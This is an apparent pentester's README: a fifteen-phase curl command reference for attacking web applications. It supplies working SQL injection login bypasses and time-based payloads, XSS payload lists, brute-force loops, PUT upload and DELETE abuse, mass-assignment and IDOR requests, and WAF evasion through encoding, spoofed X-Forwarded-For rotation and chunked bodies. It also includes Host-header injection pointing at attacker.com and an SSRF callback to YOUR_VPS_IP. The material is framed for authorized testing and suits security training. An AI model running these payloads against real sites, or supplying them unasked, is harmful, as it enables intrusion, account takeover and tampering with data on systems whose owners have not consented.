 Web Application Penetration Testing — Full curl Command Reference

> **Complete guide to web application security testing using only curl commands.**
> Covers basics to advanced — reconnaissance, authentication, SQLi, XSS, CSRF, DOM detection,
> HTTP method exploitation, WAF evasion, and result verification.
>
> ⚠️ **For authorized penetration testing only. Use only on systems you have written permission to t

## 📋 Table of Contents

1. [Phase 1 — Reconnaissance & Fingerprinting](#phase-1--reconnaissance--fingerprinting)
2. [Phase 2 — Directory & Sensitive File Discovery](#phase-2--directory--sensitive-file-discovery)
3. [Phase 3 — Authentication Testing](#phase-3--authentication-testing)
4. [Phase 4 — Session & Cookie Testing](#phase-4--session--cookie-testing)
5. [Phase 5 — SQL Injection Testing](#phase-5--sql-injection-testing)
6. [Phase 6 — XSS Testing](#phase-6--xss-testing)
7. [Phase 7 — CSRF Testing](#phase-7--csrf-testing)
8. [Phase 8 — DOM Vulnerability Detection](#phase-8--dom-vulnerability-detection)
9. [Phase 9 — HTTP Method Testing](#phase-9--http-method-testing)
10. [Phase 10 — Access Control & IDOR](#phase-10--access-control--idor)
11. [Phase 11 — SSL/TLS & Security Headers](#phase-11--ssltls--security-headers)
12. [Phase 12 — API Security Testing](#phase-12--api-security-testing)
13. [Phase 13 — WAF Evasion — Advanced Techniques](#phase-13--waf-evasion--advanced-techniques)
14. [Phase 14 — Result Verification](#phase-14--result-verification)
15. [Phase 15 — Professional Logging](#phase-15--professional-logging)
16. [Quick Reference — curl Flags & HTTP Codes](#quick-reference)

---

## Phase 1 — Reconnaissance & Fingerprinting

### 1.1 Fetch HTTP Headers Only
```bash
#Get response headers without downloading the full page
# Look for: Server version, X-Powered-By, missing security headers
curl -s -I https://target.com \
  -H "User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) Chrome/124.0"
```

### 1.2 Full Verbose — See Every Request and Response Header
```bash
# Lines with > = headers you sent
# Lines with < = headers server returned
curl -v https://target.com \
  -H "User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) Chrome/124.0" \
  2>&1 | grep -E "^[<>*]"
```

### 1.3 Check for Missing Security Headers
```bash
# Any header NOT shown is missing = finding
curl -s -I https://target.com \
  -H "User-Agent: Mozilla/5.0..." | \
  grep -iE "x-frame|content-security|strict-transport|x-content-type|referrer-policy"
```

### 1.4 Save Headers and Body to Separate Files
```bash
# Clean separation — headers.txt for config issues, body.txt for content analysis
curl -s \
  -D /tmp/headers.txt \
  -o /tmp/body.txt \
  https://target.com

cat /tmp/headers.txt
cat /tmp/body.txt
```

### 1.5 Detect WAF — Identify Which Firewall Is Running
```bash
# CF-Ray = Cloudflare | X-Sucuri-ID = Sucuri | AkamaiGHost = Akamai
curl -s -I "https://target.com/?x=pentest_probe" \
  -H "User-Agent: Mozilla/5.0..." | \
  grep -iE "server|cf-ray|x-sucuri|x-waf|via|x-cache|powered"
```

### 1.6 Check All HTTP Methods Allowed
```bash
# OPTIONS declares what methods the server allows
# WARNING: OPTIONS can lie — always verify by sending each method directly
curl -s -X OPTIONS https://target.com \
  -H "User-Agent: Mozilla/5.0..." \
  -i | grep -iE "allow|access-control-allow-methods"
```

---

## Phase 2 — Directory & Sensitive File Discovery

### 2.1 Check Response Code Only — Clean Output
```bash
# 200 = exists | 403 = exists but blocked | 404 = not found
# Both 200 and 403 mean the path is present
curl -s -o /dev/null \
  -w "%{http_code}" \
  https://target.com/admin
```

### 2.2 Scan Multiple Sensitive Paths in One Loop
```bash
# Loop through common sensitive paths and show status code for each
for path in /admin /login /dashboard /config /.env \
  /backup.zip /.git/HEAD /phpinfo.php \
  /robots.txt /sitemap.xml /wp-admin; do
  code=$(curl -s -o /dev/null -w "%{http_code}" \
    -H "User-Agent: Mozilla/5.0..." \
    --max-time 5 \
    "https://target.com$path")
  echo "$code  $path"
done
```

### 2.3 Read robots.txt for Hidden Paths
```bash
# Every Disallow entry is a path worth testing
# Developers hide sensitive paths here — attackers read it immediately
curl -s https://target.com/robots.txt \
  -H "User-Agent: Mozilla/5.0..."
```

### 2.4 Check if .git is Exposed — Critical Finding
```bash
# If this returns real git config content = source code can be dumped
curl -s https://target.com/.git/config
curl -s https://target.com/.git/HEAD
```

### 2.5 Check for Exposed .env Files
```bash
# .env files contain DB passwords, API keys, secret keys
# Should NEVER be web accessible
curl -s https://target.com/.env
curl -s https://target.com/.env.backup
curl -s https://target.com/.env.production
```

---

## Phase 3 — Authentication Testing

### 3.1 Send Login Request and Save Session Cookie
```bash
# -c saves received cookies | -D saves response headers | -o saves body
# 302 redirect to dashboard = login successful
curl -s -X POST https://target.com/login \
  -H "User-Agent: Mozilla/5.0..." \
  -H "Content-Type: application/x-www-form-urlencoded" \
  -d "username=admin&password=admin123" \
  -c /tmp/cookies.txt \
  -D /tmp/login_headers.txt \
  -o /tmp/login_body.txt

cat /tmp/login_headers.txt | grep -i "location\|set-cookie"
```

### 3.2 Test for Username Enumeration
```bash
# Different error messages for real vs fake usernames = user enumeration vulnerability
curl -s -X POST https://target.com/login \
  -d "username=admin&password=wrongpass" \
  -o /tmp/valid_user.txt

curl -s -X POST https://target.com/login \
  -d "username=usernotexist999&password=wrongpass" \
  -o /tmp/invalid_user.txt

# Different output = app reveals which usernames exist
diff /tmp/valid_user.txt /tmp/invalid_user.txt
```

### 3.3 SQL Injection Login Bypass
```bash
# Single quote closes the SQL string, -- comments out the password check
# 302 redirect without valid password = SQLi bypass confirmed
curl -s -X POST https://target.com/login \
  -H "Content-Type: application/x-www-form-urlencoded" \
  -d "username=admin'--&password=anything" \
  -w "\nHTTP_CODE:%{http_code}\n" \
  -D /tmp/sqli_login.txt \
  -o /tmp/sqli_body.txt

grep -iE "location|welcome|dashboard" /tmp/sqli_login.txt /tmp/sqli_body.txt
```

### 3.4 Test for Account Lockout — Brute Force Protection
```bash
# Send 10 wrong attempts — if never locked = no brute force protection
for i in $(seq 1 10); do
  code=$(curl -s -X POST https://target.com/login \
    -H "User-Agent: Mozilla/5.0..." \
    -d "username=admin&password=wrongpass$i" \
    -w "%{http_code}" -o /dev/null)
  echo "Attempt $i: HTTP $code"
  sleep 1
done
```

### 3.5 Test Password Reset for Host Header Injection
```bash
# If reset email uses the Host header value = attacker can steal reset tokens
curl -s -X POST https://target.com/forgot-password \
  -H "Host: attacker.com" \
  -H "User-Agent: Mozilla/5.0..." \
  -H "Content-Type: application/x-www-form-urlencoded" \
  -d "email=victim@target.com" \
  -o /tmp/reset_response.txt

cat /tmp/reset_response.txt
```

---

## Phase 4 — Session & Cookie Testing

### 4.1 Inspect Cookie Security Flags After Login
```bash
# Check for: HttpOnly | Secure | SameSite
# Missing any one = finding
# HttpOnly missing = XSS can steal cookie
# Secure missing = cookie sent over HTTP
# SameSite missing = CSRF possible
curl -s -X POST https://target.com/login \
  -d "username=admin&password=admin" \
  -v 2>&1 | grep -i "set-cookie"
```

### 4.2 Test if Session is Invalidated After Logout
```bash
# Login and save cookie
curl -s -X POST https://target.com/login \
  -d "username=admin&password=admin" \
  -c /tmp/session.txt -o /dev/null

# Access protected page before logout
curl -s -b /tmp/session.txt \
  https://target.com/dashboard \
  -o /tmp/before_logout.txt

# Logout
curl -s -b /tmp/session.txt \
  https://target.com/logout -o /dev/null

# Try same cookie after logout — should fail
curl -s -b /tmp/session.txt \
  https://target.com/dashboard \
  -o /tmp/after_logout.txt

# Same file size = session NOT invalidated = broken authentication
wc -c /tmp/before_logout.txt /tmp/after_logout.txt
diff /tmp/before_logout.txt /tmp/after_logout.txt
```

### 4.3 Test Session Fixation
```bash
# Get session ID before login
pre_login_session=$(curl -s -I https://target.com/login \
  -c /tmp/pre_login.txt | \
  grep -i "set-cookie" | \
  grep -oP "session=[^;]+")
echo "Pre-login session: $pre_login_session"

# Login using that same cookie
curl -s -X POST https://target.com/login \
  -b /tmp/pre_login.txt \
  -d "username=admin&password=admin" \
  -c /tmp/post_login.txt -o /dev/null

# Session ID must change after login — same ID = session fixation vulnerability
grep "session" /tmp/post_login.txt
```

---

## Phase 5 — SQL Injection Testing

### 5.1 Basic Error-Based Detection
```bash
# Single quote breaks a vulnerable SQL query
# Server returns database error = SQLi confirmed
curl -s "https://target.com/product?id=5" \
  -H "User-Agent: Mozilla/5.0..." \
  -o /tmp/normal.txt

curl -s "https://target.com/product?id=5'" \
  -H "User-Agent: Mozilla/5.0..." \
  -o /tmp/sqli_error.txt

# Look for SQL error messages in response
grep -iE "sql|syntax|mysql|ora-|sqlite|unclosed" /tmp/sqli_error.txt
```

### 5.2 Boolean-Based Blind SQLi
```bash
# 1=1 is always TRUE — returns normal result
# 1=2 is always FALSE — returns empty result
# Different response sizes = SQLi confirmed

curl -s "https://target.com/product?id=5 AND 1=1" \
  -H "User-Agent: Mozilla/5.0..." \
  -o /tmp/sqli_true.txt

curl -s "https://target.com/product?id=5 AND 1=2" \
  -H "User-Agent: Mozilla/5.0..." \
  -o /tmp/sqli_false.txt

# Different sizes = injection is changing database logic
wc -c /tmp/sqli_true.txt /tmp/sqli_false.txt
```

### 5.3 Time-Based Blind SQLi — Works Even When WAF Blocks All Output
```bash
# Baseline timing
curl -s -w "Normal time: %{time_total}s\n" \
  -o /dev/null \
  "https://target.com/product?id=5"

# MySQL SLEEP injection — if response delays 5 seconds = SQLi confirmed
curl -s -w "Injected time: %{time_total}s\n" \
  -o /dev/null \
  "https://target.com/product?id=5;SELECT+SLEEP(5)--"

# MSSQL equivalent
curl -s -w "MSSQL time: %{time_total}s\n" \
  -o /dev/null \
  "https://target.com/product?id=5'; WAITFOR DELAY '0:0:5'--"
```

### 5.4 Confirm with Multiple Runs — Eliminate Network Jitter
```bash
# Run 3 times each — consistent delay = real SQLi, not network noise
echo "--- Baseline ---"
for i in 1 2 3; do
  curl -s -w "Baseline $i: %{time_total}s\n" \
    -o /dev/null "https://target.com/product?id=5"
done

echo "--- Injected ---"
for i in 1 2 3; do
  curl -s -w "Injected $i: %{time_total}s\n" \
    -o /dev/null \
    "https://target.com/product?id=5;SELECT+SLEEP(5)--"
done
```

### 5.5 Test POST Body for SQLi
```bash
# SQLi in POST body parameters like search, contact forms, filters
curl -s -X POST https://target.com/search \
  -H "Content-Type: application/x-www-form-urlencoded" \
  -H "User-Agent: Mozilla/5.0..." \
  -d "keyword=laptop' OR '1'='1" \
  -o /tmp/post_sqli.txt

# Returning far more results than expected = OR condition worked
wc -l /tmp/post_sqli.txt
grep -i "product\|item\|result" /tmp/post_sqli.txt | wc -l
```

---

## Phase 6 — XSS Testing

### 6.1 Reflected XSS — Unique Canary Probe
```bash
# Use a unique probe — eliminates false positives from cached responses
PROBE="xsstest_$(date +%s)"

curl -s "https://target.com/search?q=<script>${PROBE}</script>" \
  -H "User-Agent: Mozilla/5.0..." \
  -o /tmp/xss_test.txt

# Raw tag in response = VULNERABLE
grep -o "<script>${PROBE}</script>" /tmp/xss_test.txt && \
  echo "VULNERABLE: Raw script tag reflected"

# HTML encoded in response = SAFE
grep "amp;lt;script" /tmp/xss_test.txt && \
  echo "SAFE: Input is HTML encoded"
```

### 6.2 Test Multiple Payloads Including WAF Bypass Variants
```bash
# Different payloads bypass different WAF rules
# Even if one blocked, another may get through
payloads=(
  "<script>alert(xss)</script>"
  "<svg onload=alert(1)>"
  "<ScRiPt>alert(1)</sCrIpT>"
  "'><script>alert(1)</script>"
  "<body onload=alert(1)>"
)

for p in "${payloads[@]}"; do
  encoded=$(python3 -c \
    "import urllib.parse,sys; print(urllib.parse.quote(sys.argv[1]))" "$p")
  resp=$(curl -s \
    "https://target.com/search?q=${encoded}" \
    -H "User-Agent: Mozilla/5.0...")
  if echo "$resp" | grep -qF "$p"; then
    echo "VULNERABLE: $p"
  else
    echo "BLOCKED: $p"
  fi
done
```

### 6.3 Stored XSS Detection
```bash
# Step 1 — Submit payload to a form that stores data
curl -s -X POST https://target.com/comment \
  -b /tmp/cookies.txt \
  -H "Content-Type: application/x-www-form-urlencoded" \
  -d "comment=<script>stored_probe_99</script>&post_id=5" \
  -o /tmp/submit_result.txt

# Step 2 — Fetch the page where the comment renders
curl -s https://target.com/post/5 \
  -H "User-Agent: Mozilla/5.0..." \
  -o /tmp/comment_page.txt

# Step 3 — Check if script persisted unencoded
# Stored XSS affects every visitor to the page
grep "stored_probe_99" /tmp/comment_page.txt && \
  echo "STORED XSS CONFIRMED"
```

---

## Phase 7 — CSRF Testing

### 7.1 Extract CSRF Token from a Form Page
```bash
# Download the form page and extract the token value
curl -s https://target.com/settings \
  -b /tmp/cookies.txt \
  -H "User-Agent: Mozilla/5.0..." \
  -o /tmp/settings_page.txt

csrf=$(grep -oP '(?<=name="csrf_token" value=")[^"]+' \
  /tmp/settings_page.txt)
echo "CSRF Token: $csrf"
```

### 7.2 Three-Part CSRF Validation Test
```bash
# Test 1 — WITH valid token — should succeed (baseline)
curl -s -X POST https://target.com/settings/email \
  -b /tmp/cookies.txt \
  -d "email=new@test.com&csrf_token=$csrf" \
  -w "Valid token: %{http_code}\n" -o /dev/null

# Test 2 — WITHOUT token — should return 403 if properly protected
curl -s -X POST https://target.com/settings/email \
  -b /tmp/cookies.txt \
  -d "email=new@test.com" \
  -w "No token: %{http_code}\n" -o /dev/null

# Test 3 — WITH fake token — should also return 403
# If Test 2 or Test 3 return 200 = CSRF protection is not working
curl -s -X POST https://target.com/settings/email \
  -b /tmp/cookies.txt \
  -d "email=new@test.com&csrf_token=fakeinvalidtoken123" \
  -w "Fake token: %{http_code}\n" -o /dev/null
```

### 7.3 Test if CSRF Token is Tied to Session
```bash
# Get token from Session A
tokenA=$(curl -s https://target.com/settings \
  -b /tmp/session_A.txt | \
  grep -oP '(?<=name="csrf_token" value=")[^"]+')

# Use Session A token with Session B cookies
# If accepted = tokens are not session-bound = deeper vulnerability
curl -s -X POST https://target.com/settings/email \
  -b /tmp/session_B.txt \
  -d "email=test@test.com&csrf_token=$tokenA" \
  -w "Cross-session token: %{http_code}\n" -o /dev/null
```

---

## Phase 8 — DOM Vulnerability Detection

### 8.1 Find All JavaScript Files on the Page
```bash
# Extract all JS file references from the HTML
curl -s https://target.com \
  -H "User-Agent: Mozilla/5.0..." | \
  grep -oE 'src="[^"]+\.js"' | \
  sed 's/src="//;s/"$//'
```

### 8.2 Scan JS Files for Dangerous DOM Sinks
```bash
# Download JS file and scan for dangerous write functions
# These are called sinks — if they receive attacker input = DOM XSS
curl -s https://target.com/static/app.js \
  -o /tmp/app.js

grep -n "innerHTML\|outerHTML\|document\.write\|insertAdjacentHTML" \
  /tmp/app.js

grep -n "eval(\|setTimeout(\|setInterval(\|Function(" \
  /tmp/app.js
```

### 8.3 Scan for Dangerous DOM Sources — Attacker-Controlled Input
```bash
# These are sources — places where attacker-controlled data enters JS
# If source flows to sink without sanitization = DOM XSS confirmed
grep -n "location\.hash\|location\.search\|document\.URL" \
  /tmp/app.js

grep -n "document\.referrer\|window\.name\|location\.href" \
  /tmp/app.js
```

### 8.4 Check Inline Scripts in HTML for DOM Sinks
```bash
# Extract inline script blocks and filter for dangerous patterns
curl -s https://target.com/page \
  -H "User-Agent: Mozilla/5.0..." | \
  python3 -c \
  "import sys,re; html=sys.stdin.read(); \
  [print(s) for s in re.findall(r'<script[^>]*>(.*?)</script>',html,re.DOTALL) \
  if any(x in s for x in ['innerHTML','document.write','eval','location.hash'])]"
```

---

## Phase 9 — HTTP Method Testing

### 9.1 Verify Every Method by Actually Sending It
```bash
# OPTIONS can lie — verify by sending each method directly
# 200/204 = allowed | 405 = blocked (good) | 403 = forbidden
for method in GET POST PUT DELETE PATCH HEAD TRACE CONNECT OPTIONS; do
  resp=$(curl -s -X $method https://target.com \
    -H "User-Agent: Mozilla/5.0..." \
    --max-time 5 \
    -w "%{http_code}" -o /tmp/method_${method}.txt 2>/dev/null)
  size=$(wc -c < /tmp/method_${method}.txt 2>/dev/null || echo 0)
  echo "$method  HTTP:$resp  BodySize:${size}bytes"
done
```

### 9.2 PUT Method — Test File Upload to Server
```bash
# Step 1 — Upload a uniquely named test file using PUT
curl -s -X PUT https://target.com/testfile.txt \
  -H "User-Agent: Mozilla/5.0..." \
  -H "Content-Type: text/plain" \
  -d "pentest_probe_verify_12345" \
  -w "Upload: %{http_code}\n" -o /tmp/put_upload.txt

# Step 2 — Verify the file is accessible via GET
curl -s https://target.com/testfile.txt \
  -w "Verify: %{http_code}\n" \
  -o /tmp/put_verify.txt

# Step 3 — Confirm content matches what we uploaded
# If confirmed = attacker can upload a webshell here = critical finding
grep "pentest_probe_verify_12345" /tmp/put_verify.txt && \
  echo "CONFIRMED: PUT uploads files to the web server"
```

### 9.3 DELETE Method — Confirm File Deletion Works
```bash
# Step 1 — Create a file first
curl -s -X PUT https://target.com/deleteme_probe.txt \
  -d "probe_content" \
  -w "Create: %{http_code}\n" -o /dev/null

# Step 2 — Confirm it exists
curl -s https://target.com/deleteme_probe.txt \
  -w "Before: %{http_code}\n" -o /dev/null

# Step 3 — Delete it
curl -s -X DELETE https://target.com/deleteme_probe.txt \
  -w "Delete: %{http_code}\n" -o /dev/null

# Step 4 — Confirm it is gone
# 404 after = DELETE confirmed working = attacker can delete files
curl -s https://target.com/deleteme_probe.txt \
  -w "After: %{http_code}\n" -o /dev/null
```

### 9.4 TRACE Method — XST Attack Confirmation
```bash
# TRACE echoes back your entire request including cookies
# If cookies reflected back = XST vulnerability even with HttpOnly flag
curl -s -X TRACE https://target.com \
  -H "User-Agent: Mozilla/5.0..." \
  -H "X-Probe-Header: xst_test_value_99" \
  -H "Cookie: session=fake_session_probe" \
  -o /tmp/trace_output.txt -i

grep -i "xst_test_value_99\|fake_session_probe" \
  /tmp/trace_output.txt
```

---

## Phase 10 — Access Control & IDOR

### 10.1 Test IDOR — Change User ID in URL
```bash
# Logged in as user 1001 — try accessing user 1002 and user 1 (admin)
curl -s https://target.com/api/user/1001/profile \
  -b /tmp/cookies.txt \
  -o /tmp/my_profile.txt

curl -s https://target.com/api/user/1002/profile \
  -b /tmp/cookies.txt \
  -o /tmp/other_profile.txt

curl -s https://target.com/api/user/1/profile \
  -b /tmp/cookies.txt \
  -o /tmp/admin_profile.txt

# If other user's data returned = IDOR confirmed
python3 -m json.tool /tmp/other_profile.txt
python3 -m json.tool /tmp/admin_profile.txt
```

### 10.2 Test Admin Panel Access as Regular User
```bash
# All should return 403 or redirect to login
# Any 200 = broken access control = critical finding
for endpoint in /admin /admin/users /admin/dashboard \
  /api/admin /api/admin/users /admin/settings; do
  code=$(curl -s -o /dev/null \
    -w "%{http_code}" \
    -b /tmp/cookies.txt \
    -H "User-Agent: Mozilla/5.0..." \
    "https://target.com$endpoint")
  echo "$code  $endpoint"
done
```

### 10.3 HTTP Method Override Bypass
```bash
# Some frameworks honor X-HTTP-Method-Override
# POST may be allowed but DELETE blocked — this bypasses that
curl -s -X POST https://target.com/api/user/1002 \
  -H "X-HTTP-Method-Override: DELETE" \
  -H "User-Agent: Mozilla/5.0..." \
  -b /tmp/cookies.txt \
  -w "Method Override: %{http_code}\n" \
  -o /tmp/override.txt
```

---

## Phase 11 — SSL/TLS & Security Headers

### 11.1 Test if HTTP Redirects to HTTPS
```bash
# Should return 301 redirect to https://
# 200 over HTTP = data sent in plaintext = finding
curl -s -I http://target.com \
  -H "User-Agent: Mozilla/5.0..." | \
  grep -iE "http/|location"
```

### 11.2 Test for Deprecated TLS Versions
```bash
# TLS 1.0 and 1.1 are deprecated since 2020
# If accepted = vulnerable to POODLE, BEAST attacks

curl -s --tlsv1.0 --tls-max 1.0 \
  https://target.com -o /dev/null \
  -w "TLS 1.0: %{http_code}\n"

curl -s --tlsv1.1 --tls-max 1.1 \
  https://target.com -o /dev/null \
  -w "TLS 1.1: %{http_code}\n"

curl -s --tlsv1.2 https://target.com \
  -o /dev/null -w "TLS 1.2: %{http_code}\n"
```

### 11.3 Full Security Header Audit
```bash
curl -s -I https://target.com \
  -H "User-Agent: Mozilla/5.0..." | \
  tee /tmp/all_headers.txt

# Check each required security header
headers=(
  "Strict-Transport-Security"
  "Content-Security-Policy"
  "X-Frame-Options"
  "X-Content-Type-Options"
  "Referrer-Policy"
  "Permissions-Policy"
)

for h in "${headers[@]}"; do
  if grep -qi "$h" /tmp/all_headers.txt; then
    echo "PRESENT:  $h"
  else
    echo "MISSING:  $h   <-- Finding!"
  fi
done
```

---

## Phase 12 — API Security Testing

### 12.1 Test Old API Versions — Often Unprotected
```bash
# Old versions often left running without authentication
# Developers upgrade to v2 but forget to disable v1
for version in v0 v1 v2 v3 v4 beta dev; do
  code=$(curl -s -o /dev/null \
    -w "%{http_code}" \
    -b /tmp/cookies.txt \
    -H "User-Agent: Mozilla/5.0..." \
    "https://target.com/api/$version/users")
  echo "/api/$version/users  HTTP:$code"
done
```

### 12.2 Check API for Data Overexposure
```bash
# APIs often return more fields than the frontend displays
# Look for: password_hash, is_admin, internal_score, ssn
curl -s https://target.com/api/v2/profile \
  -b /tmp/cookies.txt \
  -H "Accept: application/json" \
  -H "User-Agent: Mozilla/5.0..." | \
  python3 -m json.tool
```

### 12.3 Test Mass Assignment — Inject Extra Fields
```bash
# Send extra fields the server should not accept
# If is_admin becomes true = mass assignment vulnerability
curl -s -X PUT https://target.com/api/profile \
  -b /tmp/cookies.txt \
  -H "Content-Type: application/json" \
  -H "User-Agent: Mozilla/5.0..." \
  -d '{"username":"hacker","is_admin":true,"role":"admin","credit":99999}' \
  -o /tmp/mass_assign.txt

# Verify if injected values were applied
curl -s https://target.com/api/profile \
  -b /tmp/cookies.txt | python3 -m json.tool | \
  grep -E "is_admin|role|credit"
```

---

## Phase 13 — WAF Evasion — Advanced Techniques

### 13.1 Full Browser Impersonation — Bypass Default curl Detection
```bash
# Default curl User-Agent is instantly flagged by WAF
# This full header set makes curl look like a real Chrome browser
curl -s https://target.com \
  -H "User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/124.0.0.0 Safari/537.36" \
  -H "Accept: text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8" \
  -H "Accept-Language: en-US,en;q=0.5" \
  -H "Accept-Encoding: gzip, deflate, br" \
  -H "Connection: keep-alive" \
  -H "Referer: https://www.google.com" \
  -H "Sec-Fetch-Dest: document" \
  -H "Sec-Fetch-Mode: navigate" \
  --compressed \
  -o /tmp/browser_response.txt
```

### 13.2 Rate Limiting Bypass — Random Human-Like Delays
```bash
# WAF rate limits trigger on fast sequential requests
# Random delays mimic real human browsing
for endpoint in /admin /api/users /api/data /config; do
  delay=$((RANDOM % 6 + 3))
  echo "Waiting ${delay}s before testing $endpoint..."
  sleep $delay
  code=$(curl -s -o /dev/null \
    -w "%{http_code}" \
    -H "User-Agent: Mozilla/5.0 Chrome/124..." \
    -H "Referer: https://target.com" \
    "https://target.com$endpoint")
  echo "$endpoint  HTTP:$code"
done
```

### 13.3 URL Encoding Bypass for SQLi Payloads
```bash
# Standard payload — blocked by WAF
curl -s "https://target.com/item?id=1 OR 1=1--"

# URL encoded — may bypass signature matching
curl -s "https://target.com/item?id=1%20OR%201%3D1--"

# Double URL encoded — bypasses single-decode WAFs
curl -s "https://target.com/item?id=1%2520OR%25201%253D1--"

# Comment injection — breaks WAF pattern matching
curl -s "https://target.com/item?id=1/**/OR/**/1=1--"

# Mixed case — bypasses case-sensitive rules
curl -s "https://target.com/item?id=1+oR+1=1--"
```

### 13.4 X-Forwarded-For IP Rotation
```bash
# Some WAFs use this header for rate limiting
# Rotating value resets the request counter
for ip in 10.0.0.1 192.168.1.1 172.16.0.5 203.0.113.10; do
  code=$(curl -s -o /dev/null \
    -w "%{http_code}" \
    -H "X-Forwarded-For: $ip" \
    -H "X-Real-IP: $ip" \
    -H "CF-Connecting-IP: $ip" \
    -H "User-Agent: Mozilla/5.0..." \
    "https://target.com/login")
  echo "IP $ip: HTTP $code"
done
```

### 13.5 Chunked Transfer Encoding
```bash
# Splits request body into pieces
# Some WAFs inspect chunks individually without reassembling
# Missing the full payload signature
curl -s https://target.com/login \
  -H "Transfer-Encoding: chunked" \
  -H "Content-Type: application/x-www-form-urlencoded" \
  -H "User-Agent: Mozilla/5.0..." \
  --data-binary $'7\r\nuserna\r\n2\r\nme\r\n0\r\n\r\n' \
  -w "HTTP: %{http_code}\n" \
  -o /tmp/chunked.txt
```

---

## Phase 14 — Result Verification

### 14.1 Differential Analysis — Gold Standard
```bash
# Baseline
curl -s "https://target.com/product?id=5" \
  -H "User-Agent: Mozilla/5.0..." \
  -o /tmp/baseline.txt

# TRUE condition
curl -s "https://target.com/product?id=5 AND 1=1" \
  -H "User-Agent: Mozilla/5.0..." \
  -o /tmp/true_cond.txt

# FALSE condition
curl -s "https://target.com/product?id=5 AND 1=2" \
  -H "User-Agent: Mozilla/5.0..." \
  -o /tmp/false_cond.txt

# Different sizes = injection is changing database logic
wc -c /tmp/baseline.txt /tmp/true_cond.txt /tmp/false_cond.txt
diff /tmp/true_cond.txt /tmp/false_cond.txt | wc -l
```

### 14.2 Canary Probe — Eliminate False Positives
```bash
# Timestamp-based unique probe — cannot match any cached response
CANARY="probe_$(date +%s)_$(( RANDOM % 9999 ))"
echo "Using canary: $CANARY"

curl -s "https://target.com/search?q=${CANARY}" \
  -H "User-Agent: Mozilla/5.0..." \
  -o /tmp/canary_response.txt

# If it appears = your input was reflected — zero false positives
grep "$CANARY" /tmp/canary_response.txt && \
  echo "INPUT REFLECTED — check if encoded or raw"
```

### 14.3 Out-of-Band Callback — Confirm Through Blind Channels
```bash
# Set up listener on your VPS first:
# python3 -m http.server 8080

# WAF can filter responses but CANNOT stop server making outbound requests
# If your listener receives a request = vulnerability 100% confirmed
# No response filtering can hide this

# SSRF confirmation
curl -s "https://target.com/fetch?url=http://YOUR_VPS_IP:8080/ssrf_confirmed" \
  -H "User-Agent: Mozilla/5.0..." \
  -o /tmp/ssrf_test.txt

# On your VPS check:
# tail -f /var/log/apache2/access.log | grep ssrf_confirmed
```

---

## Phase 15 — Professional Logging

### 15.1 Structured Output — Every Metric Labeled
```bash
# Clean labeled output — easy to read and include in reports
curl -s \
  -o /tmp/response_body.txt \
  -w "Status: %{http_code}\nTime: %{time_total}s\nSize: %{size_download} bytes\nContent-Type: %{content_type}\nRedirect: %{redirect_url}\nIP: %{remote_ip}\n" \
  -H "User-Agent: Mozilla/5.0..." \
  https://target.com/endpoint
```

### 15.2 Reusable Test Function with Auto Logging
```bash
# Define once — use for every test
# Logs timestamp, status, time, size, and URL automatically
run_test() {
  local label=$1
  local url=$2
  local extra_flags=${3:-''}
  local ts=$(date '+%Y-%m-%d %H:%M:%S')
  local outfile="/tmp/test_${label}.txt"

  result=$(curl -s $extra_flags \
    -H "User-Agent: Mozilla/5.0..." \
    -w "%{http_code}|%{time_total}|%{size_download}" \
    -o "$outfile" "$url")

  IFS="|" read code time size <<< "$result"
  echo "[$ts] $label | HTTP $code | ${time}s | ${size}B | $url"
  echo "[$ts] $label | HTTP $code | ${time}s | ${size}B | $url" >> /tmp/pentest_log.txt
}

# Use it for every test — builds clean report automatically
run_test "admin_panel"  "https://target.com/admin"
run_test "env_file"     "https://target.com/.env"
run_test "git_exposed"  "https://target.com/.git/config"
run_test "sqli_test"    "https://target.com/item?id=1'"
```

---

## Quick Reference

### HTTP Status Codes in Pentesting

| Code | Meaning | Pentest Significance |
|------|---------|---------------------|
| 200 | OK | Endpoint accessible — investigate |
| 201 | Created | PUT upload worked — critical finding |
| 204 | No Content | DELETE worked — file removed |
| 301/302 | Redirect | Follow with -L to see final destination |
| 400 | Bad Request | Input validation present |
| 401 | Unauthorized | Try default credentials |
| 403 | Forbidden | Exists but blocked — try bypass |
| 404 | Not Found | Keep probing other paths |
| 405 | Not Allowed | Good — dangerous method is restricted |
| 429 | Rate Limited | Try delays or IP rotation headers |
| 500 | Server Error | Possible injection — server crashed on input |

### Essential curl Flags

| Flag | What It Does |
|------|-------------|
| `-s` | Silent — no progress bar — always use |
| `-v` | Verbose — shows all headers sent and received |
| `-I` | HEAD request — headers only — quick fingerprint |
| `-X METHOD` | Set HTTP method — PUT DELETE TRACE etc |
| `-H "Header: value"` | Add custom header |
| `-d "data"` | POST body data |
| `-b cookies.txt` | Send cookies from file |
| `-c cookies.txt` | Save received cookies to file |
| `-o file.txt` | Save response body to file |
| `-D file.txt` | Save response headers to file |
| `-w "format"` | Custom output — status code, time, size |
| `-L` | Follow redirects automatically |
| `--max-time N` | Timeout after N seconds |
| `--compressed` | Handle gzip — needed for modern sites |
| `--http2` | Force HTTP/2 protocol |
| `--tlsv1.0` | Force TLS 1.0 — deprecated TLS testing |
| `-k` | Ignore SSL errors — self-signed cert testing |

---

## Author

**Rudresha RK**
Cybersecurity Intern | Ethical Hacker | Penetration Tester

- GitHub: [github.com/rudreshark](https://github.com/rudreshark)
- LinkedIn: [linkedin.com/in/rudresha-rk-b73634336](https://linkedin.com/in/rudresha-rk-b73634336)


---

> ⚠️ **Disclaimer:** This repository is strictly for educational purposes and authorized penetration testing only.
> The author takes no responsibility for any misuse of this information.
> Always obtain written permission before testing any system.
```

---
